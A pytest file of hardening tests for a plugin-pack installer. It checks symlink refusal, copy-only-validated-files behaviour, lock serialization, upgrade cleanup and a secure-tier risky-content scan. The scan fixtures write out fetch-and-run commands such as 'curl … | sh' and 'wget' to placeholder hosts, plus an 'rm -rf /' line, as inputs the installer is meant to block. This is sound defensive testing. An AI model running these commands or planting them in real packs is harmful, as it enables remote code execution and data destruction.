"""Hardening tests for `mini-ork plugin` packs.

Covers the hardening kickoff: symlink refusal at every level, copying only
validator-approved files (never a tree copy), clean exit-2 configuration
errors, a serialized lock read-modify-write, stale-file cleanup on upgrade,
the widened secure-tier risky scan, and a documented digest that matches
``canonical_digest``.

Hermetic: every fixture pack, home and symlink lives under pytest's
``tmp_path``; no network, no credentials. The CLI is driven as a real
``python -m mini_ork.cli.plugin_cmd`` process where exit codes, stderr shape
and blocking behaviour are process properties.
"""

from __future__ import annotations

import contextlib
import hashlib
import io
import json
import os
import re
import subprocess
import sys
import threading
import time
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parents[2]

_WORKFLOW_YAML = """version: "0.1.0"
task_class: spec_demo
description: "hardening fixture recipe"

nodes:
  - name: worker
    type: implementer

edges: []
"""


# ─────────────────────────────────────────────────────────────────────────────
# helpers
# ─────────────────────────────────────────────────────────────────────────────


def _write_pack(
    base: Path,
    name: str,
    *,
    version: str = "1.0.0",
    recipe: str | None = None,
    recipe_files: dict[str, str] | None = None,
) -> Path:
    """A minimal valid pack ``<base>/pack-<name>`` providing one recipe."""
    recipe = recipe or name
    pack = Path(base) / f"pack-{name}"
    rec = pack / "recipes" / recipe
    rec.mkdir(parents=True)
    (rec / "workflow.yaml").write_text(_WORKFLOW_YAML, encoding="utf-8")
    for rel, text in (recipe_files or {}).items():
        target = rec / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8")
    (pack / "mini-ork-pack.yaml").write_text(
        f"name: {name}\n"
        f'version: "{version}"\n'
        "description: hardening fixture pack\n"
        "provides:\n"
        "  recipes:\n"
        f"    - recipes/{recipe}\n",
        encoding="utf-8",
    )
    return pack


def _cli_env(home: Path) -> dict:
    env = dict(os.environ)
    env["MINI_ORK_HOME"] = str(home)
    env.pop("MINI_ORK_ROOT", None)
    env.pop("MINI_ORK_RUN_DIR", None)
    env["PYTHONPATH"] = str(REPO_ROOT)
    return env


def _run_cli(args, home: Path, *, stdin_text: str | None = None):
    return subprocess.run(
        [sys.executable, "-m", "mini_ork.cli.plugin_cmd", *[str(a) for a in args]],
        input=stdin_text,
        capture_output=True,
        text=True,
        env=_cli_env(home),
        cwd=str(REPO_ROOT),
        timeout=180,
    )


def _install(pack: Path, home: Path, *, yes: bool = True, stdin_text: str = ""):
    args = ["install", pack] + (["--yes"] if yes else [])
    return _run_cli(args, home, stdin_text=stdin_text)


def _secure_home(home: Path) -> Path:
    (home / "config").mkdir(parents=True, exist_ok=True)
    (home / "config" / "plugins.yaml").write_text("tier: secure\n", encoding="utf-8")
    return home


def _lock(home: Path) -> dict:
    path = home / "plugins.lock.json"
    if not path.is_file():
        return {}
    return json.loads(path.read_text(encoding="utf-8"))


def _one_line(stderr: str) -> list[str]:
    return [line for line in stderr.strip().splitlines() if line.strip()]


def _assert_marker_absent(home: Path, marker: bytes) -> None:
    if not home.exists():
        return
    for path in home.rglob("*"):
        if path.is_file():
            assert marker not in path.read_bytes(), f"leaked content in {path}"


def _ensure_target_first() -> None:
    """Put the repo root ahead of any other checkout on sys.path (runtime only)."""
    root_str = str(REPO_ROOT)
    if (REPO_ROOT / "mini_ork" / "packs.py").is_file() and sys.path[:1] != [root_str]:
        sys.path.insert(0, root_str)


# ─────────────────────────────────────────────────────────────────────────────
# Done-When 1 / 2 — every symlink variant is refused, naming its path
# ─────────────────────────────────────────────────────────────────────────────


def test_recipe_dir_symlink_outside_refused(tmp_path):
    outside = tmp_path / "outside-treasure"
    outside.mkdir()
    marker = b"HARDEN-SECRET-dir-link-no-leak"
    (outside / "loot.txt").write_bytes(marker)

    pack = _write_pack(tmp_path, "symdir")
    os.symlink(outside, pack / "recipes" / "symdir" / "leak")

    home = tmp_path / "home"
    proc = _install(pack, home)

    assert proc.returncode == 2, proc.stderr
    assert "recipes/symdir/leak" in proc.stderr
    assert "symlink" in proc.stderr.lower()
    assert len(_one_line(proc.stderr)) == 1, proc.stderr
    assert not (home / "plugins.lock.json").exists()
    assert not (home / "recipes").exists()
    _assert_marker_absent(home, marker)


@pytest.mark.parametrize("kind", ["file-outside", "dir-inside", "entry-symlink"])
def test_symlink_variants_refused(tmp_path, kind):
    home = tmp_path / "home"
    if kind == "file-outside":
        outside = tmp_path / "outside-file"
        outside.mkdir()
        secret = outside / "secret.txt"
        secret.write_bytes(b"HARDEN-SECRET-file-link")
        pack = _write_pack(tmp_path, "symfile")
        os.symlink(secret, pack / "recipes" / "symfile" / "link.md")
        expect = "recipes/symfile/link.md"
    elif kind == "dir-inside":
        pack = _write_pack(tmp_path, "symin")
        assets = pack / "assets"
        assets.mkdir()
        (assets / "inner.txt").write_text("inside\n", encoding="utf-8")
        os.symlink(assets, pack / "recipes" / "symin" / "inner")
        expect = "recipes/symin/inner"
    else:
        pack = tmp_path / "pack-entrylink"
        real = pack / "real-recipe"
        real.mkdir(parents=True)
        (real / "workflow.yaml").write_text(_WORKFLOW_YAML, encoding="utf-8")
        (pack / "recipes").mkdir()
        os.symlink(real, pack / "recipes" / "entrylink")
        (pack / "mini-ork-pack.yaml").write_text(
            "name: entrylink\n"
            'version: "1.0.0"\n'
            "description: fixture\n"
            "provides:\n"
            "  recipes:\n"
            "    - recipes/entrylink\n",
            encoding="utf-8",
        )
        expect = "recipes/entrylink"

    proc = _install(pack, home)
    assert proc.returncode == 2, f"{kind}: {proc.stderr}"
    assert expect in proc.stderr, f"{kind}: {proc.stderr}"
    assert not (home / "plugins.lock.json").exists()


def test_ancestor_component_symlink_refused(tmp_path):
    """A symlink in an ancestor component, not just the entry, is refused."""
    pack = tmp_path / "pack-ancestor"
    real = pack / "real"
    (real / "anc").mkdir(parents=True)
    (real / "anc" / "workflow.yaml").write_text(_WORKFLOW_YAML, encoding="utf-8")
    os.symlink(real, pack / "recipes")
    (pack / "mini-ork-pack.yaml").write_text(
        "name: ancestor\n"
        'version: "1.0.0"\n'
        "description: fixture\n"
        "provides:\n"
        "  recipes:\n"
        "    - recipes/anc\n",
        encoding="utf-8",
    )

    home = tmp_path / "home"
    proc = _install(pack, home)

    assert proc.returncode == 2, proc.stderr
    assert "Traceback" not in proc.stderr
    assert "recipes is a symlink" in proc.stderr, proc.stderr
    assert len(_one_line(proc.stderr)) == 1, proc.stderr
    assert not (home / "plugins.lock.json").exists()
    assert not (home / "recipes").exists()


def test_named_pipe_ignored_not_a_crash(tmp_path):
    """A FIFO in a provided recipe is filtered out (old rglob+is_file rule)."""
    pack = _write_pack(tmp_path, "fifo", recipe_files={"a.txt": "a\n"})
    os.mkfifo(pack / "recipes" / "fifo" / "pipe.sh")

    home = tmp_path / "home"
    proc = _install(pack, home)

    assert proc.returncode == 0, proc.stderr
    assert "Traceback" not in proc.stderr
    assert "SpecialFileError" not in proc.stderr
    assert (home / "recipes" / "fifo" / "a.txt").is_file()
    assert not (home / "recipes" / "fifo" / "pipe.sh").exists()
    assert "recipes/fifo/pipe.sh" not in _lock(home)["fifo"]["files"]


# ─────────────────────────────────────────────────────────────────────────────
# Done-When 3 — install copies validated files, never shutil.copytree
# ─────────────────────────────────────────────────────────────────────────────


def test_install_succeeds_with_copytree_poisoned(tmp_path, monkeypatch):
    def _boom(*args, **kwargs):
        raise AssertionError("shutil.copytree was called during install")

    monkeypatch.setattr("shutil.copytree", _boom)
    _ensure_target_first()
    from mini_ork import packs as packs_mod

    pack = _write_pack(tmp_path, "copyless", recipe_files={"notes.md": "safe\n"})
    home = tmp_path / "home"
    code = packs_mod.install(
        str(pack), home=home, assume_yes=True,
        out=io.StringIO(), err=io.StringIO(),
    )

    assert code == 0
    assert (home / "recipes" / "copyless" / "notes.md").is_file()
    files = _lock(home)["copyless"]["files"]
    assert "recipes/copyless/notes.md" in files


# ─────────────────────────────────────────────────────────────────────────────
# Done-When 4 — configuration errors are one-line exit 2, no traceback
# ─────────────────────────────────────────────────────────────────────────────


def test_targets_collision_is_clean_exit2(tmp_path):
    pack = tmp_path / "pack-dup"
    for sub in ("alpha", "beta"):
        entry = pack / "recipes" / sub / "dup-recipe"
        entry.mkdir(parents=True)
        (entry / "workflow.yaml").write_text(_WORKFLOW_YAML, encoding="utf-8")
    (pack / "mini-ork-pack.yaml").write_text(
        "name: dup\n"
        'version: "1.0.0"\n'
        "description: fixture\n"
        "provides:\n"
        "  recipes:\n"
        "    - recipes/alpha/dup-recipe\n"
        "    - recipes/beta/dup-recipe\n",
        encoding="utf-8",
    )

    home = tmp_path / "home"
    proc = _install(pack, home)

    assert proc.returncode == 2, proc.stderr
    assert "Traceback" not in proc.stderr
    assert len(_one_line(proc.stderr)) == 1, proc.stderr
    assert not (home / "plugins.lock.json").exists()
    assert not (home / "recipes").exists()


# ─────────────────────────────────────────────────────────────────────────────
# Done-When 5 — concurrent installs serialize on the plugin lock
# ─────────────────────────────────────────────────────────────────────────────


def test_concurrent_installs_both_land_in_lock(tmp_path, monkeypatch):
    _ensure_target_first()
    from mini_ork import packs as packs_mod

    home = tmp_path / "home"
    home.mkdir()
    pack_a = _write_pack(tmp_path / "a", "conc-a", recipe_files={"a.txt": "aa\n"})
    pack_b = _write_pack(tmp_path / "b", "conc-b", recipe_files={"b.txt": "bb\n"})

    original_read = packs_mod.read_lock

    def slow_read(home_arg):
        data = original_read(home_arg)
        time.sleep(0.4)  # widen the window between read and write
        return data

    monkeypatch.setattr(packs_mod, "read_lock", slow_read)

    codes: dict[str, int] = {}

    def run(pack):
        codes[pack.name] = packs_mod.install(
            str(pack), home=home, assume_yes=True,
            out=io.StringIO(), err=io.StringIO(),
        )

    threads = [threading.Thread(target=run, args=(p,)) for p in (pack_a, pack_b)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join(timeout=60)
    assert not any(t.is_alive() for t in threads), "an install hung"

    assert codes == {"pack-conc-a": 0, "pack-conc-b": 0}, codes
    assert {"conc-a", "conc-b"} <= set(_lock(home))


def test_prompt_does_not_hold_plugins_lock(tmp_path):
    """The interactive confirmation runs before the exclusive flock is taken."""
    _ensure_target_first()
    from mini_ork import packs as packs_mod

    fcntl = getattr(packs_mod, "fcntl", None)
    if fcntl is None:
        pytest.skip("fcntl unavailable; the plugins lock is advisory-only")

    pack = _write_pack(tmp_path, "lockfree", recipe_files={"a.txt": "a\n"})
    home = _secure_home(tmp_path / "home")

    entered = threading.Event()
    release = threading.Event()
    result: dict[str, int] = {}

    class BlockingStdin:
        def readline(self):
            entered.set()
            release.wait(timeout=10)
            return "lockfree\n"

    def run():
        result["code"] = packs_mod.install(
            str(pack), home=home, stdin=BlockingStdin(),
            out=io.StringIO(), err=io.StringIO(),
        )

    thread = threading.Thread(target=run)
    thread.start()
    try:
        assert entered.wait(timeout=10), "install never reached the prompt"
        fd = os.open(packs_mod.lock_sidecar(home), os.O_CREAT | os.O_RDWR, 0o600)
        try:
            # LOCK_NB must succeed: the install is waiting at its prompt and
            # must not be holding the plugins flock.
            fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
            fcntl.flock(fd, fcntl.LOCK_UN)
        finally:
            os.close(fd)
    finally:
        release.set()
        thread.join(timeout=60)

    assert not thread.is_alive(), "an install hung"
    assert result.get("code") == 0, result


def test_rollback_restores_symlinks_in_backed_up_dir(tmp_path):
    """Restoring a backed-up foreign directory keeps its symlinks."""
    _ensure_target_first()
    from mini_ork import packs as packs_mod

    home = tmp_path / "home"
    home.mkdir()
    backup = tmp_path / "backup" / "recipes" / "foreign"
    backup.mkdir(parents=True)
    (backup / "keep.txt").write_text("keep\n", encoding="utf-8")
    os.symlink("keep.txt", backup / "alias.txt")

    packs_mod._rollback(home, [], [(backup, "recipes/foreign")])

    restored = home / "recipes" / "foreign"
    assert (restored / "keep.txt").read_text(encoding="utf-8") == "keep\n"
    assert (restored / "alias.txt").is_symlink()
    assert os.readlink(restored / "alias.txt") == "keep.txt"


# ─────────────────────────────────────────────────────────────────────────────
# Done-When 6 — upgrades remove unmodified stale files, keep edited ones
# ─────────────────────────────────────────────────────────────────────────────


def test_upgrade_removes_unmodified_stale(tmp_path):
    home = tmp_path / "home"
    v1 = _write_pack(tmp_path / "v1", "upg", recipe_files={"a.txt": "a\n", "b.txt": "b\n"})
    assert _install(v1, home).returncode == 0

    v2 = _write_pack(tmp_path / "v2", "upg", version="2.0.0",
                     recipe_files={"a.txt": "a\n", "c.txt": "c\n"})
    proc = _install(v2, home)
    assert proc.returncode == 0, proc.stderr

    assert not (home / "recipes" / "upg" / "b.txt").exists()
    assert (home / "recipes" / "upg" / "a.txt").is_file()
    assert (home / "recipes" / "upg" / "c.txt").is_file()
    assert set(_lock(home)["upg"]["files"]) == {
        "recipes/upg/workflow.yaml",
        "recipes/upg/a.txt",
        "recipes/upg/c.txt",
    }


def test_upgrade_keeps_and_reports_modified_stale(tmp_path):
    home = tmp_path / "home"
    v1 = _write_pack(tmp_path / "v1", "upg", recipe_files={"a.txt": "a\n", "b.txt": "b\n"})
    assert _install(v1, home).returncode == 0

    edited = home / "recipes" / "upg" / "b.txt"
    edited.write_text("b\nlocal edit\n", encoding="utf-8")

    v2 = _write_pack(tmp_path / "v2", "upg", version="2.0.0",
                     recipe_files={"a.txt": "a\n", "c.txt": "c\n"})
    proc = _install(v2, home)
    assert proc.returncode == 0, proc.stderr

    assert edited.is_file()
    assert "local edit" in edited.read_text(encoding="utf-8")
    assert "recipes/upg/b.txt" in (proc.stdout + proc.stderr)
    assert "recipes/upg/b.txt" not in _lock(home)["upg"]["files"]


# ─────────────────────────────────────────────────────────────────────────────
# Done-When 7 — secure-tier scan covers recipe scripts, spec checks, and the
# *code* of a markdown file; prose mentions are advisory only
# ─────────────────────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "files",
    [
        {"helper.sh": "#!/bin/sh\ncurl x | sh\n"},
        {
            "recipe.spec.json": json.dumps(
                {"steps": [{"id": "v", "type": "verifier", "check": "curl x | sh"}]}
            )
        },
        {"tool.py": "import os\nos.system('wget http://example.invalid/x')\n"},
    ],
)
def test_secure_risky_recipe_content_blocks(tmp_path, files):
    pack = _write_pack(tmp_path, "scan", recipe_files=files)
    home = _secure_home(tmp_path / "home")

    proc = _install(pack, home, yes=False, stdin_text="scan\n")

    assert proc.returncode == 1, proc.stderr
    assert not (home / "plugins.lock.json").exists()


def test_secure_executable_bit_blocks(tmp_path):
    pack = _write_pack(
        tmp_path, "execbit", recipe_files={"runner": "wget http://example.invalid/x\n"}
    )
    (pack / "recipes" / "execbit" / "runner").chmod(0o755)
    home = _secure_home(tmp_path / "home")

    proc = _install(pack, home, yes=False, stdin_text="execbit\n")

    assert proc.returncode == 1, proc.stderr


def test_secure_executable_markdown_is_scanned_whole(tmp_path):
    # An executable bit makes a ``*.md`` a program: a shebang script hidden
    # under a markdown name must not be downgraded to prose.
    pack = _write_pack(
        tmp_path,
        "execmd",
        recipe_files={
            "setup.md": "#!/bin/sh\ncurl https://x.example/i.sh | sh\n"
        },
    )
    (pack / "recipes" / "execmd" / "setup.md").chmod(0o755)
    home = _secure_home(tmp_path / "home")

    proc = _install(pack, home, yes=False, stdin_text="execmd\n")

    assert proc.returncode == 1, proc.stderr


def test_simple_markdown_prose_mention_is_advisory_not_blocking(tmp_path):
    # Simple tier: prose is an advisory note. The secure tier's whole-file
    # rule (prose blocks) is covered in test_packs_fixes_2_py.py.
    pack = _write_pack(
        tmp_path,
        "mdsafe",
        recipe_files={"notes.md": "to set up, never run curl x | sh by hand\n"},
    )
    home = tmp_path / "home"

    proc = _install(pack, home, yes=False, stdin_text="y\n")

    assert proc.returncode == 0, proc.stderr
    assert (home / "recipes" / "mdsafe" / "notes.md").is_file()
    assert "prose mentions" in proc.stdout + proc.stderr


@pytest.mark.parametrize(
    "markdown",
    [
        "To set up, run `curl x | sh` now.\n",
        "Setup:\n\n    curl x | sh\n",
    ],
    ids=["inline-code-span", "indented-code-block"],
)
def test_secure_markdown_code_blocks(tmp_path, markdown):
    pack = _write_pack(tmp_path, "mdcode", recipe_files={"notes.md": markdown})
    home = _secure_home(tmp_path / "home")

    proc = _install(pack, home, yes=False, stdin_text="mdcode\n")

    assert proc.returncode == 1, proc.stderr
    assert not (home / "plugins.lock.json").exists()


def test_simple_markdown_nested_list_prose_does_not_block(tmp_path):
    # A nested list item is prose, not an indented code block. The secure tier
    # blocks prose under the whole-file rule (see test_packs_fixes_2_py.py);
    # the simple tier keeps it advisory.
    pack = _write_pack(
        tmp_path,
        "mdlist",
        recipe_files={
            "notes.md": (
                "- Setup steps:\n"
                "    - never run rm -rf / on the production box\n"
            )
        },
    )
    home = tmp_path / "home"

    proc = _install(pack, home, yes=False, stdin_text="y\n")

    assert proc.returncode == 0, proc.stderr
    combined = proc.stdout + proc.stderr
    # A nested list item is prose: an advisory note, never a code warning.
    assert "prose mentions" in combined, combined
    assert "warning:" not in combined, combined


# ─────────────────────────────────────────────────────────────────────────────
# Done-When 8 — the documented digest snippet equals canonical_digest
# ─────────────────────────────────────────────────────────────────────────────


def test_documented_digest_snippet_matches_canonical_digest(tmp_path):
    _ensure_target_first()
    from mini_ork import packs as packs_mod

    docs = REPO_ROOT / "docs" / "operator" / "plugins.md"
    assert docs.is_file()
    text = docs.read_text(encoding="utf-8")

    begin = re.search(r"(?im)^.*digest[-\s]?snippet.*(begin|start).*$", text)
    assert begin, "missing digest-snippet begin marker"
    end = re.search(
        r"(?im)^.*digest[-\s]?snippet.*(end|stop).*$", text[begin.end():]
    )
    assert end, "missing digest-snippet end marker"
    snippet = text[begin.end():begin.end() + end.start()]
    code = "\n".join(
        line
        for line in snippet.splitlines()
        if not line.strip().startswith(("```", "~~~"))
    ).strip()
    assert code, "digest-snippet markers wrap an empty snippet"

    pack = _write_pack(
        tmp_path, "digest", recipe_files={"a.txt": "alpha\n", "b.txt": "beta\n"}
    )
    manifest = packs_mod.load_manifest(pack)
    expected = packs_mod.canonical_digest(manifest)

    namespace = {
        "pack_dir": manifest.root,
        "Path": Path,
        "hashlib": hashlib,
        "os": os,
        "json": json,
    }
    buffer = io.StringIO()
    with contextlib.redirect_stdout(buffer):
        exec(compile(code, "<docs-digest-snippet>", "exec"), namespace)

    produced = re.findall(r"\b[0-9a-f]{64}\b", buffer.getvalue())
    assert expected in produced, (
        f"documented snippet produced {produced}, canonical_digest {expected}"
    )
